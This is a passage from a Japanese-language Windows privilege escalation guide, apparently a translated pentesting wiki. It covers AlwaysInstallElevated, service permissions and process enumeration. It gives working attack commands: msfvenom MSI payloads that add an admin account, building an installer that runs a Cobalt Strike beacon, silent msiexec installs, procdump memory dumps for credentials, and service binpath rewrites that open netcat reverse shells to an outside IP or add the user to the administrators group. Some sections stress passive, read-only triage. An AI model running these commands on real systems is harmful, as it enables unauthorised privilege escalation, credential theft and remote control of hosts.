reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

### <span class="translation-source-anchor" id="metasploit-payloads"></span>Metasploit ペイロード

```bash
msfvenom -p windows/adduser USER=rottenadmin PASS=P@ssword123! -f msi-nouac -o alwe.msi #No uac format
msfvenom -p windows/adduser USER=rottenadmin PASS=P@ssword123! -f msi -o alwe.msi #Using the msiexec the uac won't be prompted
```

Meterpreter セッションがある場合は、**`exploit/windows/local/always_install_elevated`** モジュールを使ってこの手法を自動化できます。

### PowerUP

PowerUp の `Write-UserAddMSI` コマンドを使うと、現在のディレクトリに権限昇格用の Windows MSI バイナリを作成できます。このスクリプトは、ユーザー／グループの追加を促すコンパイル済み MSI インストーラーを書き出します（そのため、GUI へのアクセスが必要です）。

```
Write-UserAddMSI
```

作成したバイナリを実行するだけで、権限を昇格できます。

### <span class="translation-source-anchor" id="msi-wrapper"></span>MSIラッパー

このツールを使って MSI ラッパーを作成する方法については、このチュートリアルをお読みください。**ただ** **コマンドライン**を**実行**したいだけなら、「**.bat**」ファイルをラップすることもできます。


{{#ref}}
msi-wrapper.md
{{#endref}}

### <span class="translation-source-anchor" id="create-msi-with-wix"></span>WIX で MSI を作成する


{{#ref}}
create-msi-with-wix.md
{{#endref}}

### <span class="translation-source-anchor" id="create-msi-with-visual-studio"></span>Visual Studio で MSI を作成する

- Cobalt Strike または Metasploit で、`C:\privesc\beacon.exe` に**新しい Windows EXE TCP ペイロード**を**生成**します。
- **Visual Studio** を開き、**新しいプロジェクトの作成**を選択して、検索ボックスに「installer」と入力します。**Setup Wizard** プロジェクトを選択し、**次へ**をクリックします。
- プロジェクト名（例：**AlwaysPrivesc**）を入力し、場所に **`C:\privesc`** を指定して、**ソリューションとプロジェクトを同じディレクトリに配置する**を選択し、**作成**をクリックします。
- 手順 3/4（含めるファイルの選択）に進むまで**次へ**をクリックします。**追加**をクリックし、先ほど生成した Beacon ペイロードを選択します。次に**完了**をクリックします。
- **AlwaysPrivesc** プロジェクトを**ソリューション エクスプローラー**で選択し、**プロパティ**で、**TargetPlatform** を **x86** から **x64** に変更します。
  - 変更できるプロパティはほかにもあります。たとえば、**作成者**や**製造元**を変更すると、インストールされたアプリがより正規のものらしく見えます。
- プロジェクトを右クリックし、**表示 > カスタム アクション**を選択します。
- **インストール**を右クリックし、**カスタム アクションの追加**を選択します。
- **アプリケーション フォルダー**をダブルクリックし、**beacon.exe**ファイルを選択して、**OK**をクリックします。これにより、インストーラーの実行と同時にビーコンのペイロードが実行されます。
- **カスタム アクションのプロパティ**で、**Run64Bit**を**True**に変更します。
- 最後に、**ビルドします**。
  - 警告`File 'beacon-tcp.exe' targeting 'x64' is not compatible with the project's target platform 'x86'`が表示された場合は、プラットフォームがx64に設定されていることを確認してください。

### <span class="translation-source-anchor" id="msi-installation"></span>MSIのインストール

悪意のある`.msi`ファイルを**バックグラウンドで** **インストール**するには：

```
msiexec /quiet /qn /i C:\Users\Steve.INFERNO\Downloads\alwe.msi
```

この脆弱性を悪用するには、次を使用できます：_exploit/windows/local/always_install_elevated_

## <span class="translation-source-anchor" id="antivirus-and-detectors"></span>ウイルス対策と検出ツール

### <span class="translation-source-anchor" id="audit-settings"></span>監査設定

これらの設定によって**ログに記録される内容**が決まるため、注意が必要です

```
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\System\Audit
```

### WEF

Windowsイベント転送では、ログの送信先を確認できます

```bash
reg query HKLM\Software\Policies\Microsoft\Windows\EventLog\EventForwarding\SubscriptionManager
```

### LAPS

**LAPS**は**ローカル管理者パスワードの管理**を目的としており、ドメインに参加しているコンピューターごとに、パスワードが**固有でランダムに生成され、定期的に更新される**ようにします。これらのパスワードはActive Directory内に安全に保存され、ACLを通じて十分な権限を付与されたユーザーのみがアクセスできます。権限があれば、ローカル管理者のパスワードを閲覧できます。


{{#ref}}
../active-directory-methodology/laps.md
{{#endref}}

### WDigest

有効になっている場合、**平文のパスワードがLSASS（ローカル セキュリティ機関サブシステム サービス）に保存されます**。\
[**このページでWDigestの詳細を確認できます**](../stealing-credentials/credentials-protections.md#wdigest)。

```bash
reg query 'HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest' /v UseLogonCredential
```

### <span class="translation-source-anchor" id="lsa-protection"></span>LSA保護

**Windows 8.1**以降、Microsoftはローカル セキュリティ機関（LSA）の保護を強化し、信頼されていないプロセスがLSAの**メモリを読み取る**、またはコードを挿入しようとする試みを**ブロック**して、システムのセキュリティをさらに高めました。\
[**LSA保護の詳細はこちら**](../stealing-credentials/credentials-protections.md#lsa-protection)。

```bash
reg query 'HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\LSA' /v RunAsPPL
```

### <span class="translation-source-anchor" id="credentials-guard"></span>資格情報ガード

**Credential Guard**は**Windows 10**で導入されました。その目的は、Pass-the-Hash攻撃などの脅威から、デバイスに保存された資格情報を保護することです。[**Credential Guardの詳細はこちら。**](../stealing-credentials/credentials-protections.md#credential-guard)

```bash
reg query 'HKLM\System\CurrentControlSet\Control\LSA' /v LsaCfgFlags
```

### <span class="translation-source-anchor" id="cached-credentials"></span>キャッシュされた資格情報

**ドメイン資格情報**は**ローカル セキュリティ機関**（LSA）によって認証され、オペレーティングシステムのコンポーネントによって使用されます。ユーザーのログオンデータが登録済みのセキュリティパッケージによって認証されると、通常、そのユーザーのドメイン資格情報が確立されます。\
[**キャッシュされた資格情報の詳細はこちら**](../stealing-credentials/credentials-protections.md#cached-credentials)。

```bash
reg query "HKEY_LOCAL_MACHINE\SOFTWARE\MICROSOFT\WINDOWS NT\CURRENTVERSION\WINLOGON" /v CACHEDLOGONSCOUNT
```

## <span class="translation-source-anchor" id="users--groups"></span>ユーザーとグループ

### <span class="translation-source-anchor" id="enumerate-users--groups"></span>ユーザーとグループを列挙する

所属しているグループの中に、興味深い権限を持つものがないか確認してください

```bash
# CMD
net users %username% #Me
net users #All local users
net localgroup #Groups
net localgroup Administrators #Who is inside Administrators group
whoami /all #Check the privileges

# PS
Get-WmiObject -Class Win32_UserAccount
Get-LocalUser | ft Name,Enabled,LastLogon
Get-ChildItem C:\Users -Force | select Name
Get-LocalGroupMember Administrators | ft Name, PrincipalSource
```

### <span class="translation-source-anchor" id="privileged-groups"></span>特権グループ

**特権グループに所属している場合、権限を昇格できる可能性があります**。特権グループと、権限昇格のためにそれらを悪用する方法については、こちらをご覧ください。


{{#ref}}
../active-directory-methodology/privileged-groups-and-token-privileges.md
{{#endref}}

### <span class="translation-source-anchor" id="token-manipulation"></span>トークンの操作

このページで、**トークン**とは何かを**詳しく確認**してください。[**Windowsトークン**](../authentication-credentials-uac-and-efs/index.html#access-tokens)。\
以下のページで、**注目すべきトークンについて**、またその悪用方法をご覧ください。


{{#ref}}
privilege-escalation-abusing-tokens.md
{{#endref}}

### <span class="translation-source-anchor" id="logged-users--sessions"></span>ログオン中のユーザー／セッション

```bash
qwinsta
klist sessions
```

### <span class="translation-source-anchor" id="home-folders"></span>ホームフォルダー

```bash
dir C:\Users
Get-ChildItem C:\Users
```

### <span class="translation-source-anchor" id="password-policy"></span>パスワードポリシー

```bash
net accounts
```

### <span class="translation-source-anchor" id="get-the-content-of-the-clipboard"></span>クリップボードの内容を取得する

```bash
powershell -command "Get-Clipboard"
```

## <span class="translation-source-anchor" id="running-processes"></span>実行中のプロセス

### <span class="translation-source-anchor" id="file-and-folder-permissions"></span>ファイルとフォルダーのアクセス許可

まずプロセスを一覧表示し、**プロセスのコマンドラインにパスワードが含まれていないか確認します**。\
**実行中のバイナリを上書きできるか**、またはバイナリのフォルダーへの書き込み権限があり、[**DLLハイジャック攻撃**](dll-hijacking/index.html)を仕掛けられるか確認してください。

```bash
Tasklist /SVC #List processes running and services
tasklist /v /fi "username eq system" #Filter "system" processes

#With allowed Usernames
Get-WmiObject -Query "Select * from Win32_Process" | where {$_.Name -notlike "svchost*"} | Select Name, Handle, @{Label="Owner";Expression={$_.GetOwner().User}} | ft -AutoSize

#Without usernames
Get-Process | where {$_.ProcessName -notlike "svchost*"} | ft ProcessName, Id
```

実行中の[**Electron／CEF／Chromiumのデバッガー**がないか、必ず確認してください。これを悪用して権限を昇格できる場合があります](../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md)。

デバッガーのリスナーは短時間しか稼働しないことがあるため、ある時点の受動的なポートスナップショットに見当たらなくても、これまで一度も公開されていなかったとは限りません。検出したリスナーについて、そのPID、プロセスの所有者、および低権限ユーザーからアクセスできるかどうかを照合してください。アプリケーション名やデバッグフラグだけでは、ユーザーをまたいだコード実行が可能だとは判断できません。定期的な列挙は受動的に行い、デバッガーコマンドは送信しないでください。

**プロセスのバイナリのアクセス許可を確認する**

```bash
for /f "tokens=2 delims='='" %%x in ('wmic process list full^|find /i "executablepath"^|find /i /v "system32"^|find ":"') do (
	for /f eol^=^"^ delims^=^" %%z in ('echo %%x') do (
		icacls "%%z"
2>nul | findstr /i "(F) (M) (W) :\\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo.
	)
)
```

**プロセスのバイナリがあるフォルダーのアクセス許可を確認（**[**DLL ハイジャック**](dll-hijacking/index.html)）

```bash
for /f "tokens=2 delims='='" %%x in ('wmic process list full^|find /i "executablepath"^|find /i /v
"system32"^|find ":"') do for /f eol^=^"^ delims^=^" %%y in ('echo %%x') do (
	icacls "%%~dpy\" 2>nul | findstr /i "(F) (M) (W) :\\" | findstr /i ":\\ everyone authenticated users
todos %username%" && echo.
)
```

### <span class="translation-source-anchor" id="snort-dynamic-preprocessor-directories"></span>Snortの動的プリプロセッサーディレクトリ

Snort 2は、`snort.exe -c <config>`で選択された設定ファイルで宣言されている`dynamicpreprocessor directory`から共有ライブラリを読み込めます。別のアカウントでSnortを実行するスケジュールタスクまたはサービスについては、その設定ファイルと、宣言されたモジュールディレクトリのACLを確認してください。そのディレクトリにトークンでファイルを作成できる場合、そのタスクまたはサービスが次にモジュールを読み込む際にコード実行につながる可能性があるため、調査対象となります。実行アカウントの実効権限、アクティブな設定、モジュールの互換性、拒否設定や共有制限を確認してください。ディレクトリに書き込み可能であることだけでは、権限昇格が成立するとは限りません。[Snortの動的プリプロセッサーに関するドキュメント](https://www.snort.org/documents/dpx-readme)では、実行時のモジュール読み込みについて説明しています。

### <span class="translation-source-anchor" id="privileged-web-service-with-a-writable-document-root"></span>ドキュメントルートに書き込み可能な特権Webサービス

Windows版Apacheのインストールでは、サービスの実行ファイルパスと実行アカウントを、アクティブな`httpd.conf`内の`DocumentRoot`と照合してください。一般的なXAMPP構成では、`C:\xampp\apache\conf\httpd.conf`と、設定されたドキュメントルートのACLを確認します。多くの場合、ドキュメントルートは`C:\xampp\htdocs`です。Apacheが`LocalSystem`として実行されているとき、低い権限のユーザーがそのルートにファイルを作成できる場合、サーバー側コードの実行によってホストの権限境界を越えられる可能性があります。サービスが稼働中であること、該当パスが実際に配信されていること、サーバー側ハンドラーがそのファイル形式を処理することを確認してください。ルートに書き込み可能であることだけで確認できるのは、ファイルの作成が可能だということだけです。ファイルを書き込まずにACLを確認してください。

```powershell
Get-CimInstance Win32_Service -Filter "Name='Apache2.4'" | Select-Object Name, State, StartName, PathName
Select-String -Path 'C:\xampp\apache\conf\httpd.conf' -Pattern '^\s*DocumentRoot\s+'
icacls 'C:\xampp\htdocs'
```

一般的なWAMP構成では、サービスの参照先はバージョン番号付きの`C:\wamp64\bin\apache\apache*\bin\httpd.exe`（32ビット構成では`C:\wamp\...`）である場合があります。設定ファイルはその隣の`conf\httpd.conf`にあり、既定のルートは`C:\wamp64\www`または`C:\wamp\www`です。サービスの実際の実行ファイル、実行時のID、実効`DocumentRoot`（`${INSTALL_DIR}`の展開と仮想ホストによる上書きを含む）、およびルートのACLをあわせて確認してください。WAMPのディレクトリに書き込み可能であっても、Apacheが`SYSTEM`として実行されていることや、送信されたファイルを実行することが確認できるわけではありません。[Apacheのドキュメントでは、Windowsサービスが設定ファイルを選択する方法を説明しています](https://httpd.apache.org/docs/2.4/platform/windows.html#winnt-service)。

### <span class="translation-source-anchor" id="writable-iis-root-and-application-pool-network-identity"></span>書き込み可能なIISルートとアプリケーションプールのネットワークID

IISでは、書き込み可能な物理ディレクトリを`applicationHost.config`内の**稼働中のサイトまたはアプリケーション**に対応付け、設定されているプールとサーバー側ハンドラーを特定してください。配信対象のディレクトリに置いたコードがプールの権限で実行されるのは、IISがそのファイル形式を処理し、該当ルートにアクセスできる場合に限られます。書き込み可能なディレクトリをコード実行とみなす前に、現在のユーザーが実効的にファイルを作成できるか、サイトが稼働中か、ハンドラーとパスごとの上書き設定を確認してください。

ASP.NETの動的コンパイルについては、アプリケーションのコンパイルディレクトリに生成されるファイルという、別の確認対象があります。既定では、該当する.NET Frameworkのインストール先の下にある`Temporary ASP.NET Files`ディレクトリが使用されますが、アプリケーションの`<compilation tempDirectory>`によって変更されることがあります。[Microsoftのドキュメントでは、場所とアプリケーションごとのサブディレクトリについて説明しています](https://learn.microsoft.com/en-us/previous-versions/aspnet/ms366723%28v%3Dvs.100%29)。また、[アプリケーションプール同士が互いを信頼しない場合、コンパイルディレクトリを分離することを推奨しています](https://learn.microsoft.com/en-us/iis/manage/creating-websites/provisioning-iis-7-sites-for-shared-hosting#configuring-aspnet-temporary-compilation-directories)。低い権限のトークンで、**特定の**アプリケーションのキャッシュ内にある生成済みソースを変更できる場合、そのアプリケーションが、より高い権限を持つ[ワーカープロセスの ID](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities)で再コンパイルするかどうかを確認します。ファイルまたはディレクトリの ACL だけでは、コード実行の証明にはなりません。キャッシュと、アクティブなアプリケーション、有効なトークンと ACL、コンパイル設定、プロセス ID、再コンパイルのタイミングを照合してください。読み取り専用でメタデータを確認してください。列挙中にコンパイルを実行したり、キャッシュファイルを変更したりしないでください。

`ApplicationPoolIdentity` または `NetworkService` として構成された IIS プールは、ローカルのトークンが低い権限であっても、通常はドメインリソースに対して**ホストコンピューターのアカウント**として認証します。`LocalSystem` はローカルですでに高い権限を持ち、ネットワーク上でもコンピューターアカウントを使用します。一方、`LocalService` は通常、匿名のネットワーク資格情報を提示します。`SpecificUser` プールは、代わりに構成済みのアカウントを使用します。[Microsoft はこれらの ID の種類を説明しており](https://learn.microsoft.com/en-us/iis/configuration/system.applicationhost/applicationpools/add/processmodel)、[アプリケーションプールのネットワーク ID](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities)についても説明しています。ID 設定が省略されている場合、プールの既定値が継承されることがあります。既定値は IIS の世代によって異なるため、プール名から推測せず、有効な構成を確認してください。コンピューターアカウントのネットワーク ID を持つプールでコード実行に至る場合、その**特定のコンピューター**のディレクトリ権限を評価してください。[DCSync](../active-directory-methodology/dcsync.md)にはドメイン名前付けコンテキストに対するレプリケーション権限が必要です。マシンアカウントのチケットやホストの役割だけでは、その権限があることの証明にはなりません。受動的な列挙では、ファイルのアップロード、ネットワーク認証、チケットの要求を行わずに、構成と ACL を確認してください。

ヘルパープロセスを起動する ASP.NET ハンドラーのソースを読み取れる場合は、リクエスト由来の値が認証、復号、検証、コマンド構築を経てどのように処理されるかを追跡してください。デコードしたトークンを `ProcessStartInfo("cmd", "/c ...")` に連結するハンドラーでは、シェルのメタ文字によってコマンドが変わる可能性があります。[Microsoft は `cmd` の特殊文字について説明しています](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/cmd)。信頼されていない呼び出し元が実際にデコード後の値に影響を与え、ハンドラーに到達できることを確認し、そのうえで有効なアプリケーションプール ID または偽装された ID と、子プロセスの ID を特定してください。ソースの行を読み取れること、localhost でリスナーが動作していること、またはトークン形式に弱点があることだけでは、特権コマンド実行の証明にはなりません。受動的な列挙では、偽造リクエストを送信したりヘルパーを実行したりせずに、ソースとプールの構成を確認してください。

Windows 上の PHP サービスでは、リクエストで制御されるパスを[`include` または `require`](https://www.php.net/manual/en/function.include.php)に渡すと、ワーカーの ID で、低い権限のユーザーが書き込み可能な PHP ファイルが評価される可能性があります。リクエストがその文に到達できること、解決されたパスが低い権限のユーザーには変更可能でワーカーには読み取り可能なファイルを指していること、適用される PHP のパス制限が include を許可していること、そしてワーカーが実際により高い権限で実行されていることを確認してください。ループバックリスナーや書き込み可能なファイルだけでは、この一連の条件が成立することの証明にはなりません。受動的な列挙中にエンドポイントを呼び出さず、ソース、サービス ID、ファイル ACL を確認してください。

### <span class="translation-source-anchor" id="memory-password-mining"></span>メモリ内パスワードの抽出

sysinternals の **procdump** を使うと、実行中のプロセスのメモリダンプを作成できます。FTP などのサービスでは、**資格情報がメモリ内に平文で保存されている**ため、メモリをダンプして資格情報を読み取ってみてください。

```bash
procdump.exe -accepteula -ma <proc_name_tasklist>
```

### <span class="translation-source-anchor" id="insecure-gui-apps"></span>安全でない GUI アプリ

**SYSTEM として実行されるアプリケーションでは、ユーザーが CMD を起動したり、ディレクトリを参照したりできる場合があります。**

例:「Windows ヘルプとサポート」（Windows + F1）で「コマンド プロンプト」を検索し、「クリックしてコマンド プロンプトを開く」をクリックします

### <span class="translation-source-anchor" id="privileged-project-file-import"></span>特権アカウントによるプロジェクトファイルのインポート

書き込み権限の低いユーザーが利用できるドロップディレクトリからプロジェクトを自動的に開くアプリケーションは、インポーターのアカウントのもとで入力の信頼境界を越えます。**実際の書き込み可能なパス**、それを開くプロセスまたはタスク、その実効 ID、パーサーのビルドを確認します。[過去にあった Ghidra のプロジェクトを開く／復元する際の問題](https://github.com/NationalSecurityAgency/ghidra/issues/71)により、プロジェクトのメタデータで XML 外部エンティティが許可されていました；Windows では、[送信 SMB および NTLM のポリシー](https://learn.microsoft.com/en-us/windows-server/storage/file-server/smb-ntlm-blocking)で許可されている場合、ネットワークエンティティによってインポートアカウントから認証が行われる可能性があります。これは認証情報の露出につながる可能性を示すものであり、直ちに管理者アクセスが得られるという意味ではありません。応答を利用するには、別の認可済みまたは脆弱な経路が必要であり、現行ビルドについては実際のパッチ適用状況を確認する必要があります。受動的な列挙中に細工されたプロジェクトを開かないでください。インポートのワークフローと ACL を調査してください。

## <span class="translation-source-anchor" id="services"></span>サービス

Service Control Manager（SCM）オブジェクトの[`SC_MANAGER_CREATE_SERVICE`権限](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights)は、既存のサービスに対する権限とは別です。その権限に対する読み取り専用の[`OpenSCManager`アクセス要求](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-openscmanagerw)が成功しても、調査の手がかりにすぎず、新しいサービスを実行できる証拠にはなりません。[`CreateService`はハンドルを返します](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-createservicew)。そのハンドルには、作成時に要求されたサービスアクセス権が付与されます；後でサービスを再度開く際には別途アクセスチェックが行われ、元のハンドルを使用できた場合でも失敗することがあります。実効ローカルトークンまたはリモートトークン、許可されたハンドル権限、サービスアカウント、起動ポリシー、実行ファイルのパスをそれぞれ確認してください。受動的な列挙中にサービスを作成または開始しないでください。

リモートでのサービスインストール経路については、これらの SCM 権限に加え、対象上の共有フォルダーに**同じネットワークログオン**で書き込めること、その基盤となる NTFS ACL、そしてサービスアカウントが実行できるローカルの実行ファイルパスを照合してください。SCM 権限が異例なほど広範で、ファイル配置経路も存在する場合、非管理者アカウントでもこの境界を越える可能性があります。管理共有が必須条件というわけではありません。共有への書き込み権限だけ、または SCM のサービス作成に関する手がかりだけでは、新しいサービスをより高い権限の ID で起動できるとは判断できません。

既存のサービスは、ヘルパーがその`ImagePath`に存在しない場合でも、起動時、終了時、または別のライフサイクルイベントでヘルパー実行ファイルを呼び出すことがあります。ヘルパー名が下位ユーザーから書き込み可能なディレクトリに解決され、そのサービスがより高い権限の ID で実行されている場合、ヘルパーファイルの欠落は条件付きで置き換え候補となります。**実際のサービスコードまたは文書化されたヘルパー呼び出し**、解決された実行ファイルのパスと検索順序、ディレクトリの作成権限、サービスの ID、利用可能なライフサイクルトリガーを確認してください。サービスディレクトリへの書き込みが可能であることやファイルが欠落していることだけでは、サービスがそのファイルを読み込むとは判断できません。受動的な調査ではサービスを開始または停止しないでください。

既存のサービスでは、[`SERVICE_START`により`StartService`に引数を渡すことができます](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-startservicew)；これは[`SERVICE_CHANGE_CONFIG`とは別の権限です](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights)。サービスの開始権限を単なる制御権以上のものとして扱う前に、サービスのコードまたは文書化されたインターフェイスを確認してください。呼び出し元が選択した引数をログまたはエクスポート先のパスとして使用する場合は、サービスの実行アカウント、引数から書き込みに至る正確なフロー、パスの制限、および**作成されたファイル**のアクセス許可を確認してください。保護されたディレクトリへの書き込みが権限昇格につながるのは、そのファイルを受け入れる別の特権コンシューマーまたはローダーがある場合に限られます。書き込み可能なログやサービスの開始権限だけでは不十分です。受動的なインベントリ調査では、サービスを開始したりテストファイルを作成したりしないでください。

NSClient++監視エージェントでは、読み取り可能な`nsclient.ini`は**設定を確認する手掛かり**です。Web認証情報が含まれている場合があり、`boot.ini`によって設定ファイルの参照先が別の場所に変更されている可能性もあります。実際のサービスアカウント、WEBリスナーとアクセス ポリシー、および認証済みロールが設定やスクリプトを変更できるかどうかを確認してください。特権で実行されるには、さらに`CheckExternalScripts`（または別の有効な実行経路）、コマンドを登録または変更する実効権限、およびサービスの実行アカウントでそのコマンドを実行するトリガーが必要です。ループバック専用のリスナーでもローカルユーザーから到達できる場合がありますが、ファイルパス、パスワード、またはリスナーだけでは、そうした権限があることの証明にはなりません。受動的な列挙中に秘密情報を表示したりWeb APIを呼び出したりせず、メタデータとアクセス許可を確認してください。[NSClient++のファイル構成](https://nsclient.org/docs/concepts/file-layout/)、[Webとスクリプトのセキュリティガイダンス](https://nsclient.org/docs/setup/securing/)、および[外部スクリプトの設定](https://nsclient.org/docs/reference/check/CheckExternalScripts/)を参照してください。

`ImagePath`が`nssm.exe`であるサービスについては、サービスの実際の実行アカウントと、その`HKLM\SYSTEM\CurrentControlSet\Services\<name>\Parameters\Application`の値を確認してください。[NSSMは子アプリケーションをそこに保存します](https://git.nssm.cc/nssm/nssm/src/96e7f4484a3dc962482c240909fd52b0e0226a60/registry.h)。一方、`AppDirectory`は設定された作業ディレクトリです。ラッパーのアクセス許可だけでサービスの境界全体を判断する前に、子実行ファイルとその親ディレクトリのACLを確認してください。その子プロセスが公開するローカルのWCFまたはSOAPエンドポイントは、別途確認すべき手掛かりです。権限の低いユーザーからリスナーに到達できること、正確な操作がそのユーザーの入力を受け付けること、そしてサービスの子プロセスがより高い権限で安全でない操作を実行することを確認してください。サービスアカウント、エンドポイントURL、または書き込み可能なパスだけでは、権限昇格の証明にはなりません。受動的な列挙中にサービス操作を呼び出すのは避けてください。

カスタムWCF操作では、呼び出し元が制御できる文字列がPowerShellランスペースに渡される箇所を追跡してください。[`Pipeline.Commands.AddScript`はスクリプトテキストを追加します](https://learn.microsoft.com/en-us/dotnet/api/system.management.automation.runspaces.commandcollection.addscript)、また、[`Pipeline.Invoke`はパイプラインを実行します](https://learn.microsoft.com/en-us/dotnet/api/system.management.automation.runspaces.pipeline.invoke)。[`netTcpBinding`とWindowsトランスポート認証情報の組み合わせ](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/wcf/transport-of-nettcpbinding)はクライアントを認証しますが、その**特定の**操作を呼び出す権限と、ランスペースの実効IDは別途確認する必要があります。権限の低い呼び出し元の入力から、より高い権限を持つサービスIDで実行される`AddScript`までの経路は、コード実行の境界となります。リスニングポート、認証済みクライアント、または無関係なアセンブリ内の未使用メソッドだけでは証明になりません。列挙中にエンドポイントを呼び出すことなく、導入済みサービス、コントラクト、認可、および偽装の設定を静的に確認してください。

サービス トリガーを使用すると、名前付きパイプ/RPCエンドポイントのアクティビティ、ETWイベント、IPアドレスの利用可能状態、デバイスの到着、GPOの更新など、特定の条件が発生したときにWindowsがサービスを開始できます。SERVICE_START権限がなくても、トリガーを発生させて特権サービスを開始できる場合がよくあります。列挙とアクティブ化の手法については、こちらを参照してください。

-
{{#ref}}
service-triggers.md
{{#endref}}

### <span class="translation-source-anchor" id="visual-studio-diagnostic-collector-service"></span>Visual Studio診断コレクター サービス

C/C++ ツールを含む Visual Studio のインストールには、`VSStandardCollectorService150` が含まれる場合があります。これは `LocalSystem` として実行されるよう構成された診断サービスです。[CVE-2024-20656](https://www.mdsec.co.uk/2024/01/cve-2024-20656-local-privilege-escalation-in-vsstandardcollectorservice150-service/) では、ジャンクションとオブジェクトマネージャーリンクの競合を利用して、サービスの DACL リセット先をリダイレクトしました。実証された権限昇格には、使用可能な Visual Studio Setup WMI Provider の MSI 修復パスと、その `C:\ProgramData\Microsoft\VisualStudio\SetupWMI\MofCompiler.exe` ターゲットも必要でした。このコンポーネントは 2024 年 1 月に修正されました。

受動的なトリアージでは、そのサービスのアカウントとバイナリパスを調べ、Setup WMI コンパイラーパスが存在するかを確認し、インストール済みコンポーネントのパッチ適用状況を検証してください。サービスエントリ、Visual Studio の製品バージョン、またはコンパイラーファイルだけでは、ホストに脆弱性があるとは判断できません。調査のためにサービスを開始したり、修復を実行したりする必要はありません。

サービスの一覧を取得します：

```bash
net start
wmic service list brief
sc query
Get-Service
```

### <span class="translation-source-anchor" id="permissions"></span>アクセス許可

**sc** を使用して、サービスの情報を取得できます

```bash
sc qc <service_name>
```

各サービスに必要な特権レベルを確認するには、_Sysinternals_ の **accesschk** バイナリを使用することをお勧めします。

```bash
accesschk.exe -ucqv <Service_Name> #Check rights for different groups
```

「Authenticated Users」がいずれかのサービスを変更できるかどうかを確認することをお勧めします：

```bash
accesschk.exe -uwcqv "Authenticated Users" * /accepteula
accesschk.exe -uwcqv %USERNAME% * /accepteula
accesschk.exe -uwcqv "BUILTIN\Users" * /accepteula 2>nul
accesschk.exe -uwcqv "Todos" * /accepteula ::Spanish version
```

[XP 用の accesschk.exe はここからダウンロードできます](https://github.com/ankh2054/windows-pentest/raw/master/Privelege/accesschk-2003-xp.exe)

### <span class="translation-source-anchor" id="enable-service"></span>サービスを有効にする

次のようなエラーが発生した場合（たとえば SSDPSRV で）：

_システム エラー 1058 が発生しました。_\
_サービスが無効になっているか、有効なデバイスが関連付けられていないため、サービスを開始できません。_

次のコマンドで有効にできます

```bash
sc config SSDPSRV start= demand
sc config SSDPSRV obj= ".\LocalSystem" password= ""
```

**サービス upnphost は動作に SSDPSRV に依存しています（XP SP1 の場合）。**

この問題の**別の回避策**は、次を実行することです：

```
sc.exe config usosvc start= auto
```

### <span class="translation-source-anchor" id="modify-service-binary-path"></span>**サービスのバイナリパスを変更する**

「Authenticated users」グループがサービスに対する **SERVICE_ALL_ACCESS** を持つ場合、サービスの実行可能バイナリを変更できます。変更して実行するには、**sc** を使用します：

```bash
sc config <Service_Name> binpath= "C:\nc.exe -nv 127.0.0.1 9988 -e C:\WINDOWS\System32\cmd.exe"
sc config <Service_Name> binpath= "net localgroup administrators username /add"
sc config <Service_Name> binpath= "cmd \c C:\Users\nc.exe 10.10.10.10 4444 -e cmd.exe"

sc config SSDPSRV binpath= "C:\Documents and Settings\PEPE\meter443.exe"
```

### <span class="translation-source-anchor" id="restart-service"></span>サービスを再起動する

```bash
wmic service NAMEOFSERVICE call startservice
net stop [service name] && net start [service name]
```

さまざまなアクセス許可を通じて、権限を昇格できる可能性があります：

- **SERVICE_CHANGE_CONFIG**：サービスバイナリを再構成できます。
- **WRITE_DAC**：アクセス許可の再構成を可能にし、その結果、サービス構成を変更できるようになります。
- **WRITE_OWNER**：所有権の取得とアクセス許可の再構成を許可します。
- **GENERIC_WRITE**：サービス構成を変更する権限を継承します。
- **GENERIC_ALL**：サービス構成を変更する権限も継承します。

この脆弱性の検出と悪用には、_exploit/windows/local/service_permissions_ を利用できます。

### <span class="translation-source-anchor" id="services-binaries-weak-permissions"></span>サービスバイナリのアクセス許可が弱い場合

サービスが **`LocalSystem`**、**`LocalService`**、**`NetworkService`**、または特権を持つドメインアカウントとして実行されている一方で、**低権限ユーザーがサービスのEXEまたはその親フォルダーを変更できる場合**、サービスは多くの場合、**バイナリを置き換えてサービスを再起動する**ことで乗っ取ることができます。

**サービスによって実行されるバイナリを変更できるか**、またはバイナリが配置されている**フォルダーへの書き込み権限**があるかを確認します（[**DLLハイジャック**](dll-hijacking/index.html)）。\
**wmic**（system32にはありません）を使うと、サービスによって実行されるすべてのバイナリを取得できます。また、**icacls**でアクセス許可を確認できます。

```bash
for /f "tokens=2 delims='='" %a in ('wmic service list full^|find /i "pathname"^|find /i /v "system32"') do @echo %a >> %temp%\perm.txt

for /f eol^=^"^ delims^=^" %a in (%temp%\perm.txt) do cmd.exe /c icacls "%a" 2>nul | findstr "(M) (F) :\"
```

**sc**と**icacls**を使うこともできます。

```bash
sc qc <service_name>
icacls "C:\path\to\service.exe"

sc query state= all | findstr "SERVICE_NAME:" >> C:\Temp\Servicenames.txt
FOR /F "tokens=2 delims= " %i in (C:\Temp\Servicenames.txt) DO @echo %i >> C:\Temp\services.txt
FOR /F %i in (C:\Temp\services.txt) DO @sc qc %i | findstr "BINARY_PATH_NAME" >> C:\Temp\path.txt
```

**`Everyone`**、**`BUILTIN\Users`**、または **`Authenticated Users`** に付与された危険なACLを探します。特に、サービスの実行ファイルまたはその格納ディレクトリに対する **`(F)`**、**`(M)`**、または **`(W)`** に注意してください。実用的な悪用手順は次のとおりです。<sup>[[27]](#references)</sup>

1. `sc qc <service_name>`を使ってサービスアカウントと実行ファイルのパスを確認します。
2. `icacls <path>`を使ってバイナリに書き込み可能であることを確認します。
